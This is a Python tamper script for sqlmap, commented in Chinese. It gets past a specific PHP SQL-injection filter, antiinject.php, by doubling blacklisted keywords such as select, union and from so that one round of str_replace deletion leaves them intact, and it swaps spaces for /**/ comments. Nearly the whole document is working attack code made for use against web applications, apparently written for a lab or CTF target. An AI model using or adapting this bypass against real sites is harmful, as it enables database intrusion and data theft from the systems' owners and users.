"""
sqlmap tamper script: 双写绕过 antiinject.php 单次 str_replace 过滤
antiinject() 先 strtolower(), 再用 str_replace 将关键词替换为空字符串(仅一次)。
绕过方式：关键词双写，例如 select → seselectect
         过滤后：去掉中间 select → 剩余 select

关键: 必须 count=1 单次替换，避免 from → frfrfromomom 的多次双写问题

用法: sqlmap -u "..." --tamper=doublewrite
放置位置: sqlmap 的 tamper 目录，或当前目录通过 --tamper=./doublewrite.py
"""

import re


def tamper(payload, **kwargs):
    if not payload:
        return payload

    # antiinject.php 中被过滤的关键词（与源码一致）
    keywords = [
        "select", "union", "and", "from", "char", "or",
        "count", "master", "name", "pass", "admin",
        "order", "=", ";",
    ]

    result = payload

    for kw in keywords:
        if kw in ("=", ";"):
            continue
        mid = len(kw) // 2
        doubled = kw[:mid] + kw + kw[mid:]
        # count=1: 只替换第一个匹配，避免重复双写
        result = re.sub(
            re.escape(kw),
            doubled,
            result,
            count=1,
            flags=re.IGNORECASE
        )

    # 空格被 antiinject 删除，用注释符替代
    result = result.replace(' ', '/**/')

    return result
